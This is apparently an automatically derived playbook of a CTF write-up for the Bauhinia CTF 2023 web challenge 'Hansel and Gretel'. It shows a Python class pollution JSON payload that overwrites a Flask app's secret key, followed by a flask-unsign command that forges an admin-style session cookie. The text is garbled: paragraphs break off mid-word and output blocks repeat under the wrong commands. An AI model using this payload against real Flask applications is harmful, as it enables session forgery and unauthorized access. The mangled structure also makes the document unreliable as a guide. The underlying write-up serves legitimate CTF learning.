# Hansel and Gretel

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-37DF9F19E5D85FB4`
> Repository: siunam321/CTF-Writeups
> Original path: Bauhinia-CTF-2023/Web/Hansel-and-Gretel/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Bauhinia-CTF-2023/Web/Hansel-and-Gretel/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** Bauhinia CTF 2023
**Difficulty:** 

## Description

32 solves / 90 points Author: hollow Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

32 solves / 90 points Author: hollow Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Hansel and Gretel and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, strings, file, docker

## Phases

### enumeration: Enumeration

Home page: In here, we can view Hansel and Gretel's bulletin board, and there's a post called "Our First Adventure!". In this challenge, we can download a file: Dockerfile: This Docker image will install Python's Flask framework and run start.sh: Then, it'll run python3 /app/app.py every 10 minutes (600 seconds). In /app/app.py, we can see there's a few routes. Route /flag: When the Flask's session's user is witch, it'll render the flag's value from the environment variable. Hmm... Which means w

```bash
FROM ubuntu:20.04

ENV FLAG <REDACTED_FLAG>

RUN apt update && apt install -y python3 python3-pip
RUN pip3 install requests flask flask-session

RUN mkdir /app
COPY app /app
COPY start.sh /start.sh
RUN chmod 555 /start.sh

WORKDIR /app

CMD [ "/start.sh" ]
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:08(HKT)]
└> file hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz 
hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:10(HKT)]
└> tar xf hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz 
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:13(HKT)]
└> ls -lah chall 
total 20K
drwxr-xr-x 3 siunam nam 4.0K Aug 18 02:07 .
drwxr-xr-x 3 siunam nam 4.0K Aug 21 09:04 ..
drwxr-xr-x 3 siunam nam 4.0K Aug 18 02:07 app
-rw-r--r-- 1 siunam nam  258 Aug 18 02:14 Dockerfile
-rw-r--r-- 1 siunam nam   72 Aug 18 02:07 start.sh
...
[...]
app = Flask(__name__)
app.config["SECRET_KEY"] = str(os.urandom(32))
app.config["SESSION_COOKIE_HTTPONLY"] = False
app.add_template_global(randint)
[...]
@app.route("/flag")
def flag():
    if session.get("user") != "witch":
        return render_template("template.html", status=403, message="You are not the witch.")
    return render_template("template.html", status=200, message=os.e

### enumeration: Enumeration (command 2)

Home page: In here, we can view Hansel and Gretel's bulletin board, and there's a post called "Our First Adventure!". In this challenge, we can download a file: Dockerfile: This Docker image will install Python's Flask framework and run start.sh: Then, it'll run python3 /app/app.py every 10 minutes (600 seconds). In /app/app.py, we can see there's a few routes. Route /flag: When the Flask's session's user is witch, it'll render the flag's value from the environment variable. Hmm... Which means w

```bash
#!/bin/bash
set -e
while true; do timeout 600 python3 /app/app.py ; done
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:08(HKT)]
└> file hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz 
hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:10(HKT)]
└> tar xf hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz 
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:13(HKT)]
└> ls -lah chall 
total 20K
drwxr-xr-x 3 siunam nam 4.0K Aug 18 02:07 .
drwxr-xr-x 3 siunam nam 4.0K Aug 21 09:04 ..
drwxr-xr-x 3 siunam nam 4.0K Aug 18 02:07 app
-rw-r--r-- 1 siunam nam  258 Aug 18 02:14 Dockerfile
-rw-r--r-- 1 siunam nam   72 Aug 18 02:07 start.sh
...
[...]
app = Flask(__name__)
app.config["SECRET_KEY"] = str(os.urandom(32))
app.config["SESSION_COOKIE_HTTPONLY"] = False
app.add_template_global(randint)
[...]
@app.route("/flag")
def flag():
    if session.get("user") != "witch":
        return render_template("template.html", status=403, message="You are not the witch.")
    return render_template("template.html", status=200, message=os.e

### enumeration: Enumeration (command 3)

Home page: In here, we can view Hansel and Gretel's bulletin board, and there's a post called "Our First Adventure!". In this challenge, we can download a file: Dockerfile: This Docker image will install Python's Flask framework and run start.sh: Then, it'll run python3 /app/app.py every 10 minutes (600 seconds). In /app/app.py, we can see there's a few routes. Route /flag: When the Flask's session's user is witch, it'll render the flag's value from the environment variable. Hmm... Which means w

```python
@app.route("/load_bulletins", methods=["POST"])
def load_bulletins():
    return bulletin_board.load(), 200, {"Content-Type": "application/json"}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:08(HKT)]
└> file hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz 
hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:10(HKT)]
└> tar xf hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz 
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:13(HKT)]
└> ls -lah chall 
total 20K
drwxr-xr-x 3 siunam nam 4.0K Aug 18 02:07 .
drwxr-xr-x 3 siunam nam 4.0K Aug 21 09:04 ..
drwxr-xr-x 3 siunam nam 4.0K Aug 18 02:07 app
-rw-r--r-- 1 siunam nam  258 Aug 18 02:14 Dockerfile
-rw-r--r-- 1 siunam nam   72 Aug 18 02:07 start.sh
...
[...]
app = Flask(__name__)
app.config["SECRET_KEY"] = str(os.urandom(32))
app.config["SESSION_COOKIE_HTTPONLY"] = False
app.add_template_global(randint)
[...]
@app.route("/flag")
def flag():
    if session.get("user") != "witch":
        return render_template("template.html", status=403, message="You are not the witch.")
    return render_template("template.html", status=200, message=os.e

### exploitation: Exploitation

Let's test it locally! app_modified.py: In here, I added a new route called /check, and it'll render and print out the Flask's secret's value. Currently the Flask's secret is a 32 bits of random strings. To overwrite it, we can send the following class pollution payload to /save_bulletins POST route: Then, check the secret's value: Nice! We successfully overwritten the Flask's secret! Let's do it again on the challenge's instance! Then copy the session cookie's value and decode it via flask-unsi

Documented artifact:
{
    "new_content":
    [
        {
            "title": "foobar",
            "text": "blah"
        }
    ],
    "__class__":
    {
        "__init__":
        {
            "__globals__":
            {
                "__loader__":
                {
                    "__init__":
                    {
                        "__globals__":
                        {
                            "sys":
                            {
                                "modules":
                                {
                                    "__main__":
                                    {
                                        "app":
                                        {
                                            "secret_key": "pwned"
                                        }
                                    }
                                }
                            }
                        }
                    }
                }

**Expected:** [...]
@app.route("/check")
def checkIsPolluted():
    print(bulletin_board.__class__.__init__.__globals__['__loader__'].__init__.__globals__['sys'].modules['__main__'].app.secret_key)
    return render_template("template.html", status=200, message=app.config["SECRET_KEY"])

if __name__ == "__main__":
    app.run(host="0.0.0.0", port="3000", debug=True)
...
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel/chall/app)-[2023.08.21|10:19:38(HKT)]
└> python3 app_modified.py 
 * Serving Flask app 'app_modified'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:3000
 * Running on http://{target_ip}:3000
[...]
...
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|10:26:58(HKT)]
└> flask-unsign --decode --cookie 'eyJ1c2VyIjoiaGFuc2VsICYgZ3JldGVsIn0.ZOK3eQ.k_ijKh66tNctzYGXOT7mT-D61N4'
{'user': 'hansel & gretel'}

### exploitation: Exploitation (command 2)

Let's test it locally! app_modified.py: In here, I added a new route called /check, and it'll render and print out the Flask's secret's value. Currently the Flask's secret is a 32 bits of random strings. To overwrite it, we can send the following class pollution payload to /save_bulletins POST route: Then, check the secret's value: Nice! We successfully overwritten the Flask's secret! Let's do it again on the challenge's instance! Then copy the session cookie's value and decode it via flask-unsi

```bash
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|10:28:09(HKT)]
└> flask-unsign --sign --cookie "{'user': 'witch'}" --secret 'pwned'
eyJ1c2VyIjoid2l0Y2gifQ.ZOLLvQ.2dNDxgmb-KruQMGetUJEUyDsQrU
```

**Expected:** [...]
@app.route("/check")
def checkIsPolluted():
    print(bulletin_board.__class__.__init__.__globals__['__loader__'].__init__.__globals__['sys'].modules['__main__'].app.secret_key)
    return render_template("template.html", status=200, message=app.config["SECRET_KEY"])

if __name__ == "__main__":
    app.run(host="0.0.0.0", port="3000", debug=True)
...
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel/chall/app)-[2023.08.21|10:19:38(HKT)]
└> python3 app_modified.py 
 * Serving Flask app 'app_modified'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:3000
 * Running on http://{target_ip}:3000
[...]
...
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|10:26:58(HKT)]
└> flask-unsign --decode --cookie 'eyJ1c2VyIjoiaGFuc2VsICYgZ3JldGVsIn0.ZOK3eQ.k_ijKh66tNctzYGXOT7mT-D61N4'
{'user': 'hansel & gretel'}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Bauhinia-CTF-2023/Web/Hansel-and-Gretel/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Bauhinia-CTF-2023/Web/Hansel-and-Gretel/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
